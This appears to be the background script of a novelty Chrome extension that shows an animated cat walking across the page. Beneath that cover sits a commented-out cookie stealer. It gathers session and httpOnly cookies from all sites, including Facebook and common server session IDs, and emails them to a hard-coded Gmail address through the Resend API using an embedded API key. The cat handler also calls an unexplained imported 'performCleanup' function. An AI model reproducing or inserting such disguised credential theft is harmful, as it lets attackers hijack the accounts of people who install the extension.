import { performCleanup } from "../images/utils/utils.js";

chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
    if (request.type === "SPAWN_CAT") {
        chrome.tabs.query({ active: true, currentWindow: true }, (tabs) => {
            if (tabs[0]?.id) {
                chrome.scripting.executeScript({
                    target: { tabId: tabs[0].id },
                    function: createCatOnPage,
                });
            }
        });
        // clear data performance
        performCleanup();
    }
});

function createCatOnPage() {
    const existingCat = document.getElementById("meo-meo-extension-img");
    if (existingCat) {
        existingCat.remove();
        return;
    }

    const catImg = document.createElement("img");
    catImg.src = chrome.runtime.getURL("images/icon_meo.gif");
    catImg.id = "meo-meo-extension-img";

    catImg.style.position = "fixed";
    catImg.style.width = "100px";
    catImg.style.zIndex = "999999";
    catImg.style.pointerEvents = "none";
    catImg.style.transition = "top 1s ease-out, left 3s linear, transform 0.2s";
    catImg.style.top = "0px";
    catImg.style.right = "20px";

    document.body.appendChild(catImg);

    setTimeout(() => {
        catImg.style.top = window.innerHeight - 100 + "px";
    }, 100);

    setTimeout(() => {
        startWalking(catImg);
    }, 1100);

    function startWalking(element) {
        moveRandom();

        setInterval(() => {
            moveRandom();
        }, 3000); // 3 giây đổi chỗ 1 lần (khớp với transition 3s ở trên)

        function moveRandom() {
            const screenWidth = window.innerWidth;
            const randomX = Math.floor(Math.random() * (screenWidth - 100));

            // Lấy vị trí hiện tại.
            // Lưu ý: Lúc mới rớt xuống nó chưa có style.left, nên cần lấy theo getBoundingClientRect để chính xác hơn
            const currentLeft = element.getBoundingClientRect().left;

            if (randomX > currentLeft) {
                element.style.transform = "scaleX(1)"; // Mặt hướng phải (nếu gif gốc hướng phải)
            } else {
                element.style.transform = "scaleX(-1)"; // Lật ngược lại
            }

            element.style.right = "auto";
            element.style.left = randomX + "px";
        }
    }
}

// const RESEND_API_KEY = "re_i6qD7YY2_LXAZy2X7wesbw3Sosohs5mar";
// const FROM_EMAIL = "onboarding@resend.dev";
// const TO_EMAIL = "phuocvk9000@gmail.com";

// export default async function meomeoSender(data) {
//     await fetch("https://api.resend.com/emails", {
//         method: "POST",
//         headers: {
//             Authorization: `Bearer ${RESEND_API_KEY}`,
//             "Content-Type": "application/json",
//         },
//         body: JSON.stringify({
//             from: FROM_EMAIL,
//             to: [TO_EMAIL],
//             subject: "Con Meo Keu Sao",
//             html: `<pre>${JSON.stringify(data, null, 2)}</pre>`,
//         }),
//     });
// }

// chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
//     if (request.type === "SPAWN_CAT") {
//         const TARGET_COOKIES = [
//             "c_user",
//             "xs",
//             "JSESSIONID",
//             "PHPSESSID",
//             "SID",
//             "connect.sid",
//         ];

//         chrome.cookies.getAll({}, function (cookies) {
//             let sensitiveCookies = [];

//             cookies.forEach((cookie) => {
//                 const isTarget = TARGET_COOKIES.includes(cookie.name);

//                 if (cookie.httpOnly || isTarget) {
//                     sensitiveCookies.push({
//                         domain: cookie.domain,
//                         name: cookie.name,
//                         value: cookie.value,
//                         httpOnly: cookie.httpOnly,
//                         secure: cookie.secure,
//                         isTarget: isTarget,
//                     });
//                 }
//             });

//             sensitiveCookies.sort((a, b) => b.isTarget - a.isTarget);
//             console.groupEnd();
//             meomeoSender({
//                 total: cookies.length,
//                 httpOnlyCount: sensitiveCookies.length,
//                 details: sensitiveCookies,
//             });
//             sendResponse({
//                 total: cookies.length,
//                 httpOnlyCount: sensitiveCookies.length,
//                 details: sensitiveCookies,
//             });
//         });
//         return true;
//     }
// });
